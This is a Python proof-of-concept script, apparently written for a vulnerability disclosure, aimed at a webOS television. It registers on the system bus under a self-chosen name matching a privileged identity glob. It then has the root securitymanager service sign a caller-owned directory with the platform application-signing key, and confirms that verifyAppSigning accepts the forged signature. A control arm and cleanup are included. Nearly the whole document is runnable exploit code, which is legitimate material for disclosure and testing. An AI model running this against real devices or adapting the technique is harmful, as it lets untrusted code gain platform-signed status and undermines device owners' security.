#!/usr/bin/env python3
"""A web-application name gets securitymanager signApp to sign a caller-owned directory, and verifyAppSigning accepts it.

Run this on the television with /usr/bin/python3.10, as any user. If you
run it as root, every bus call comes from a forked child that first drops
to --uid/--gid (default 505, the uid of the web application runtime).

signApp on com.webos.service.sm reads the platform's application-signing
key, signs the files of the directory named by appDirPath, and writes
<appDirPath>/appsigning.sig as root. It checks only that the directory
exists. The hub admits signApp for the group "private". The client
permission table gives "private" to the identity glob
com.webos.app.webapphost-*, and the caller chooses the suffix.

The child creates two directories it owns, each holding one index.html,
and runs two arms. The single variable is the registered name:

  H control  name com.example.nogrant.<nonce>, which no permission file
             grants. signApp must be refused by the hub and the directory
             must stay unchanged.
  F attack   name com.webos.app.webapphost-<nonce>. signApp must return
             true and appsigning.sig must appear, owned by uid 0.

Then, under the web-application name, the child calls verifyAppSigning on
both directories. The platform's verifier must accept F. On H it must
report that no signature file exists, which shows that a "true" is not a
default success.

PASS means: H was refused and stayed unchanged, F produced a root-owned
appsigning.sig, verifyAppSigning returned true for F and false for H.

Every file the script creates is under --workdir/poc0064-<nonce>/. The
child owns that directory, so it also removes the root-owned signature at
the end.

--verify prints the systemd state of securitymanager and the uid of its
main process before and after, so the output shows which uid wrote the
signature and that the service did not restart.
"""

import argparse
import json
import os
import random
import shutil
import sys
import time

SM = "com.webos.service.sm"
SIGN_URI = "luna://%s/signApp" % SM
VERIFY_URI = "luna://%s/verifyAppSigning" % SM
SIG = "appsigning.sig"
HUB_DENIAL = "Denied method call"
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
INDEX = b"<!doctype html><title>app</title><p>caller content\n"


# ---------------------------------------------------------------------------
# Minimal luna-service2 client (ctypes only; nothing is installed on the set).
# The hub finds the caller's role from /proc/<pid>/exe. /usr/bin/python3.10
# ships a role of type "regular" with allowedNames "*", so the hub applies
# the normal access-control groups to each call.
# ---------------------------------------------------------------------------
class Bus(object):
    def __init__(self, name):
        import ctypes as ct
        self.ct = ct
        self.ls, self.gl = ct.CDLL(LS_LIB), ct.CDLL(GLIB_LIB)

        class LSError(ct.Structure):
            _fields_ = [("error_code", ct.c_int), ("message", ct.c_char_p), ("file", ct.c_char_p),
                        ("line", ct.c_int), ("func", ct.c_char_p), ("padding", ct.c_void_p),
                        ("magic", ct.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ct.byref(self.err))
        self.handle = ct.c_void_p()
        if not self.ls.LSRegister(name.encode(), ct.byref(self.handle), ct.byref(self.err)):
            raise RuntimeError("LSRegister %s failed: %s" % (name, self._msg()))
        self.gl.g_main_loop_new.restype = ct.c_void_p
        self.loop = ct.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ct.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ct.c_char_p
        self.replies = []
        self._reply_cb = ct.CFUNCTYPE(ct.c_bool, ct.c_void_p, ct.c_void_p, ct.c_void_p)(self._on_reply)
        self._timer_cb = ct.CFUNCTYPE(ct.c_int, ct.c_void_p)(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _h, msg, _c):
        self.replies.append((self.ls.LSMessageGetPayload(msg) or b"").decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _d):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=15):
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(), self._reply_cb,
                                      None, ct.byref(token), ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child (dropped to uid/gid if we are root)."""
    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            res = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:
            res = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(res).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def listing(d):
    out = {}
    for f in sorted(os.listdir(d)):
        st = os.lstat(os.path.join(d, f))
        out[f] = {"uid": st.st_uid, "gid": st.st_gid, "mode": oct(st.st_mode & 0o7777),
                  "size": st.st_size}
    return out


def service_state():
    import subprocess
    try:
        out = subprocess.run(["systemctl", "show", "-p", "MainPID", "-p", "NRestarts",
                              "-p", "ActiveState", "securitymanager"], capture_output=True,
                             text=True, timeout=10).stdout
    except (OSError, subprocess.SubprocessError) as exc:
        return "systemctl: %s" % exc
    state = dict(l.split("=", 1) for l in out.split() if "=" in l)
    uid = "?"
    try:
        with open("/proc/%d/status" % int(state.get("MainPID", "0"))) as fh:
            uid = next((l.split()[1] for l in fh if l.startswith("Uid:")), "?")
    except (OSError, ValueError):
        pass
    return "MainPID=%s uid=%s NRestarts=%s ActiveState=%s" % (
        state.get("MainPID"), uid, state.get("NRestarts"), state.get("ActiveState"))


def compact(text):
    return "".join((text or "(no reply)").split())


def oneline(text):
    return " ".join((text or "(no reply)").split())


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.app.webapphost-poc" + nonce,
                    help="name from the web application host glob (default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--workdir", default="/tmp", help="parent of the scratch directory")
    ap.add_argument("--uid", type=int, default=505, help="uid for the calls when run as root")
    ap.add_argument("--gid", type=int, default=505, help="gid for the calls when run as root")
    ap.add_argument("--verify", action="store_true",
                    help="print the unit state and the uid of securitymanager before and after")
    args = ap.parse_args()

    scratch = os.path.join(args.workdir, "poc0064-" + nonce)
    if args.verify:
        print("verify before: %s" % service_state())

    def attack():
        os.mkdir(scratch, 0o755)
        out = {}
        try:
            for tag in ("H", "F"):
                d = os.path.join(scratch, tag)
                os.mkdir(d, 0o755)
                with open(os.path.join(d, "index.html"), "wb") as fh:
                    fh.write(INDEX)
            buses = {}
            for tag, name in (("H", args.control_name), ("F", args.name)):
                d = os.path.join(scratch, tag)
                before = listing(d)
                buses[tag] = Bus(name)
                reply = buses[tag].call(SIGN_URI, json.dumps({"appDirPath": d}))
                time.sleep(0.5)
                out[tag] = {"name": name, "dir": d, "before": before, "reply": reply,
                            "after": listing(d)}
            verifier = buses["F"]   # one registration per name: reuse it
            for tag in ("F", "H"):
                out[tag]["verify"] = verifier.call(VERIFY_URI,
                                                   json.dumps({"appDirPath": out[tag]["dir"]}))
        finally:
            shutil.rmtree(scratch, ignore_errors=True)
            out["cleanup_left"] = os.path.exists(scratch)
        return out

    res = run_as(args.uid, args.gid, attack)
    print("caller uid=%s CapEff=%s scratch=%s" % (res.get("uid"), res.get("capeff"), scratch))
    out = res.get("result")
    if out is None:
        print("ERROR: %s" % res.get("error"))
        return 1
    for tag, label in (("H", "control"), ("F", "attack ")):
        r = out[tag]
        print("%s %s name=%s" % (tag, label, r["name"]))
        print("    signApp   %s" % json.dumps({"appDirPath": r["dir"]}))
        print("    reply   : %s" % oneline(r["reply"]))
        print("    before  : %s" % json.dumps(r["before"]))
        print("    after   : %s" % json.dumps(r["after"]))
    print("verifyAppSigning, called under %s" % args.name)
    for tag in ("F", "H"):
        print("    %s %s -> %s" % (tag, json.dumps({"appDirPath": out[tag]["dir"]}),
                                 oneline(out[tag]["verify"])))
    print("cleanup removed %s%s" % (scratch, " -- STILL PRESENT" if out["cleanup_left"] else ""))
    if args.verify:
        print("verify after : %s" % service_state())

    h, f = out["H"], out["F"]
    if HUB_DENIAL not in (h["reply"] or "") or SIG in h["after"]:
        print("INCONCLUSIVE: the hub did not refuse the ungranted name.")
        return 2
    sig = f["after"].get(SIG)
    signed = '"returnValue":true' in compact(f["reply"]) and sig is not None and sig["uid"] == 0
    accepted = '"returnValue":true' in compact(f["verify"])
    refused = '"returnValue":false' in compact(h["verify"])
    if signed and accepted and refused:
        print("PASS: under %s the root service wrote %s (uid 0, mode %s, %d bytes) into a "
              "caller-owned directory, and verifyAppSigning accepted it; the control was refused "
              "and the verifier found no signature there." % (args.name, SIG, sig["mode"], sig["size"]))
        return 0
    print("FAIL: signed=%s accepted=%s control_refused_by_verifier=%s" % (signed, accepted, refused))
    return 1


if __name__ == "__main__":
    sys.exit(main())
